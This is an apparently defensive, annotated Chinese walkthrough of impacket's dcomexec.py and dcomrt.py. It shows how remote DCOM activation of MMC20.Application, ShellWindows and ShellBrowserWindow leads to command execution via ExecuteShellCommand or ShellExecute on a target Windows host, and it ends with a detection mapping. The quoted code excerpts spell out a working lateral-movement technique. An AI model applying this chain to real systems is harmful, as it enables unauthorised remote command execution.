# 拆解注释：`dcomexec.py` 三大 COM 对象激活链与 `dcomrt.py` 远程激活

- 原文件 A：`上游原文/impacket/examples/dcomexec.py`，行范围 12–25（头注释的 CLSID 列表）、84–102（`getInterface`）、134–178（三条分支）、372–383（`execute_remote`）、437–485（`RemoteShellMMC20`）
- 原文件 B：`上游原文/impacket/impacket/dcerpc/v5/dcomrt.py`，行范围 995–1012（`DCOMConnection.__init__`）、1108–1112（`CoCreateInstanceEx`）、1132–1137（`CLASS_INSTANCE` 认证默认值）、1829–1856（`IRemoteSCMActivator.RemoteCreateInstance`）
- 上游与许可：fortra/impacket，commit `0b1d15555abfcc71c9990b84e7a50d5008488107`，**Apache 2.0 改写版**（`上游原文/impacket/LICENSE`）。说明：仅逐行静态阅读，**未在任何环境运行、未向任何主机发起 DCOM 激活**。

## 1. 头注释：三个 CLSID 与前提（dcomexec.py 12–25 行）

```python
# dcomexec.py 12–25
# Description:
#   A similar approach to psexec but executing commands through DCOM.        # 13
#   Currently supported objects are:
#     1. MMC20.Application (49B2791A-B1AE-4C90-9B8E-E860BA07F889) - Tested Windows 7, Windows 10, Server 2012R2  # 16
#     2. ShellWindows (9BA05972-F6A8-11CF-A442-00A0C90A8F39)     - ...                                       # 17
#     3. ShellBrowserWindow (C08AFD90-F2A1-11D1-8455-00A0C91F3880) - ...                                    # 18
#   Drawback is it needs DCOM, hence, I have to be able to access DCOM ports at the target machine.          # 20–21
#   Original discovery by Matt Nelson (@enigma0x3):                                                         # 23
#   https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/               # 24
#   https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/                                     # 25
```

三个 CLSID 分别对应：`mmc.exe` 的 MMC20.Application 自动化对象、`explorer.exe` 中已注册窗口的 ShellWindows 集合、以及 `explorer.exe` 的 ShellBrowserWindow 浏览器窗口。它们都实现 `IDispatch`，因此 `dcomexec` 能通过 `GetIDsOfNames` + `Invoke` 调用方法。

## 2. `getInterface`：解析 `OBJREF`（dcomexec.py 84–102 行）

```python
# dcomexec.py 84–102
def getInterface(self, interface, resp):
    objRefType = OBJREF(b''.join(resp))['flags']          # 86：读 OBJREF 变体标签
    objRef = None
    if objRefType == FLAGS_OBJREF_CUSTOM:                 # 88：自定义封送（不同进程内的对象）
        objRef = OBJREF_CUSTOM(b''.join(resp))
    elif objRefType == FLAGS_OBJREF_HANDLER:              # 90：代理/处理程序
        objRef = OBJREF_HANDLER(b''.join(resp))
    elif objRefType == FLAGS_OBJREF_STANDARD:             # 92：标准（跨机最常见）
        objRef = OBJREF_STANDARD(b''.join(resp))
    elif objRefType == FLAGS_OBJREF_EXTENDED:             # 94
        objRef = OBJREF_EXTENDED(b''.join(resp))
    else:
        logging.error("Unknown OBJREF Type! 0x%x" % objRefType)  # 97
    return IRemUnknown2(INTERFACE(interface.get_cinstance(), None, interface.get_ipidRemUnknown(),
                                  objRef['std']['ipid'], oxid=objRef['std']['oxid'], oid=objRef['std']['oxid'],
                                  target=interface.get_target()))  # 99–102：用 std 中的 ipid/oxid 构造 IRemUnknown2
```

`IRemUnknown2` 是 DCOM 的引用计数/QueryInterface 遥控器；后续调用 `Invoke` 拿到接口指针后，客户端会用这里的 `ipid`/`oxid` 再发 `RemQueryInterface2` 类调用。**`oxidResolver=True`**（`dcomexec.py:125-126` 的 `DCOMConnection(target, ..., oxidResolver=True)`）会在需要时把 OXID 解析成真正的地址——这也是检测上“客户端与目标 135 端口 + 高端口”的来源。

## 3. 三条对象分支（dcomexec.py 134–178 行）

```python
# dcomexec.py 134–143（ShellWindows）
if self.__dcomObject == 'ShellWindows':
    iInterface = dcom.CoCreateInstanceEx(string_to_bin('9BA05972-F6A8-11CF-A442-00A0C90A8F39'), IID_IDispatch)  # 136
    iMMC = IDispatch(iInterface)                                            # 137
    resp = iMMC.GetIDsOfNames(('Item',))                                    # 138
    resp = iMMC.Invoke(resp[0], 0x409, DISPATCH_METHOD, dispParams, 0, [], [])  # 139：Item() 枚举窗口
    iItem = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))  # 140
    resp = iItem.GetIDsOfNames(('Document',))                               # 141
    resp = iItem.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])  # 142
    pQuit = None                                                            # 143
```

```python
# dcomexec.py 144–156（ShellBrowserWindow 与 MMC20）
elif self.__dcomObject == 'ShellBrowserWindow':
    iInterface = dcom.CoCreateInstanceEx(string_to_bin('C08AFD90-F2A1-11D1-8455-00A0C91F3880'), IID_IDispatch)  # 146
    iMMC = IDispatch(iInterface); resp = iMMC.GetIDsOfNames(('Document',))   # 148
    resp = iMMC.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])  # 149
    pQuit = iMMC.GetIDsOfNames(('Quit',))[0]                                 # 150
elif self.__dcomObject == 'MMC20':
    iInterface = dcom.CoCreateInstanceEx(string_to_bin('49B2791A-B1AE-4C90-9B8E-E860BA07F889'), IID_IDispatch)  # 152
    iMMC = IDispatch(iInterface); resp = iMMC.GetIDsOfNames(('Document',))   # 154
    resp = iMMC.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])  # 155
    pQuit = iMMC.GetIDsOfNames(('Quit',))[0]                                 # 156
```

```python
# dcomexec.py 161–176
iDocument = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))  # 161
if self.__dcomObject == 'MMC20':
    resp = iDocument.GetIDsOfNames(('ActiveView',))                         # 164
    resp = iDocument.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])  # 165
    iActiveView = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))  # 167
    pExecuteShellCommand = iActiveView.GetIDsOfNames(('ExecuteShellCommand',))[0]  # 168
    self.shell = RemoteShellMMC20(self.__share, (iMMC, pQuit), (iActiveView, pExecuteShellCommand), ...)  # 169
else:
    resp = iDocument.GetIDsOfNames(('Application',))                        # 171
    resp = iDocument.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])  # 172
    iActiveView = IDispatch(self.getInterface(iMMC, resp['pVarResult']['_varUnion']['pdispVal']['abData']))  # 174
    pExecuteShellCommand = iActiveView.GetIDsOfNames(('ShellExecute',))[0]  # 175
    self.shell = RemoteShell(self.__share, (iMMC, pQuit), (iActiveView, pExecuteShellCommand), ...)  # 176
```

差异点：MMC20 走 `Document.ActiveView.ExecuteShellCommand`（4 个字符串参数）；ShellWindows/ShellBrowserWindow 走 `Document.Application.ShellExecute`（5 个参数）。这决定了 `RemoteShell.execute_remote` 与 `RemoteShellMMC20.execute_remote` 两个不同的 `DISPPARAMS` 构造。

## 4. MMC20 的 `ExecuteShellCommand` 调用（dcomexec.py 437–485 行）

```python
# dcomexec.py 446–483
command = '/Q /c ' + data                                                # 446
if self._noOutput is False:
    command += ' 1> ' + '\\\\127.0.0.1\\%s' % self._share + self._output + ' 2>&1'  # 449：回环重定向到本机共享
dispParams = DISPPARAMS(None, False)
dispParams['cArgs'] = 4                                                  # 453：ExecuteShellCommand 四参数
...
arg0['_varUnion']['bstrVal']['asData'] = self._shell                     # 459：szApplication
arg1['_varUnion']['bstrVal']['asData'] = self._pwd                       # 465：szWorkingDir（_pwd='C:\windows\system32'，218 行）
arg2['_varUnion']['bstrVal']['asData'] = command                         # 471：szCommandLine
arg3['_varUnion']['bstrVal']['asData'] = '7'                             # 477：szParam（窗口样式 7 = SW_SHOWMINNOACTIVE）
dispParams['rgvarg'].append(arg3)                                       # 478–481：COM DISPPARAMS 逆序压栈
dispParams['rgvarg'].append(arg2)
dispParams['rgvarg'].append(arg1)
dispParams['rgvarg'].append(arg0)
self._executeShellCommand[0].Invoke(self._executeShellCommand[1], 0x409, DISPATCH_METHOD, dispParams, 0, [], [])  # 483–484
self.get_output()                                                        # 485：读 \\127.0.0.1\<share>\<output>
```

参数顺序的正确性完全依赖“`rgvarg` 逆序”这一 COM 约定：压栈顺序是 arg3→arg0，最终按 `(szApplication, szCommandLine, szWorkingDir, szParam)` 对应——与微软 `ISnapinAbout`/`MMC20.Application` 文档一致。

## 5. DCOM 传输层的认证默认值（dcomrt.py 995–1012、1132–1137 行）

```python
# dcomrt.py 995–1012
def __init__(self, target, username='', password='', domain='', lmhash='', nthash='', aesKey='', TGT=None, TGS=None,
             authLevel=RPC_C_AUTHN_LEVEL_PKT_PRIVACY, oxidResolver=False, doKerberos=False, kdcHost=None, remoteHost=None):  # 996
    ...
    self.__authLevel = authLevel          # 1006：默认 PKT_PRIVACY（加密，非仅签名）
    self.__portmap = None                 # 1007
    self.__oxidResolver = oxidResolver    # 1008
    self.__doKerberos = doKerberos        # 1009
    self.initConnection()                 # 1012
```

```python
# dcomrt.py 1132–1137
class CLASS_INSTANCE:
    def __init__(self, ORPCthis, stringBinding, portmap=None):
        ...
        self.__authType = RPC_C_AUTHN_WINNT           # 1136：NTLM 类认证
        self.__authLevel = RPC_C_AUTHN_LEVEL_PKT_PRIVACY  # 1137：数据包隐私（加密）
```

## 6. 远程激活：`RemoteCreateInstance` 的 135 端口 RPC（dcomrt.py 1108–1112、1829–1856 行）

```python
# dcomrt.py 1108–1112
def CoCreateInstanceEx(self, clsid, iid):
    scm = IRemoteSCMActivator(self.__portmap)      # 1109：绑定到端点映射器拿到的 IRemoteSCMActivator
    iInterface = scm.RemoteCreateInstance(clsid, iid)  # 1110：在目标 SCM 上激活 CLSID
    self.initTimer()                               # 1111：启动定期 Ping（维持 OXID 引用）
    return iInterface                              # 1112
```

```python
# dcomrt.py 1829–1856
def RemoteCreateInstance(self, clsId, iid):
    # Only supports one interface at a time
    self.__portmap.bind(IID_IRemoteSCMActivator)   # 1831：在 epmapper 连接上绑定激活器接口
    ORPCthis = ORPCTHIS()                          # 1833
    ORPCthis['cid'] = generate()                   # 1834：本次激活的因果 ID
    ORPCthis['flags'] = 1                          # 1836
    activationBLOB['CustomHeader']['destCtx'] = 2  # 1843：destCtx=2 → 远程（REMOTE_ACTIVATION）
    # 1846–1856：依次放入四个结构 CLSID_InstantiationInfo、CLSID_ActivationContextInfo、
    #            CLSID_ServerLocationInfo、CLSID_ScmRequestInfo
```

检测映射：`RemoteCreateInstance` 是**目标 SCM 的 `IRemoteSCMActivator`** 收到的一次 DCOM 激活请求，对应 `Microsoft-Windows-DistributedCOM` 的 10028/10016 类事件与目标 135 端口上的 RPC 调用；激活成功后真正承载命令的进程是 `explorer.exe` 或 `mmc.exe`（4688 中父进程即它们，命令行可见 `cmd.exe /Q /c ...`），输出文件落在 `ADMIN$`（5145 / Sysmon 11），并由 `\\127.0.0.1` 回环读取。
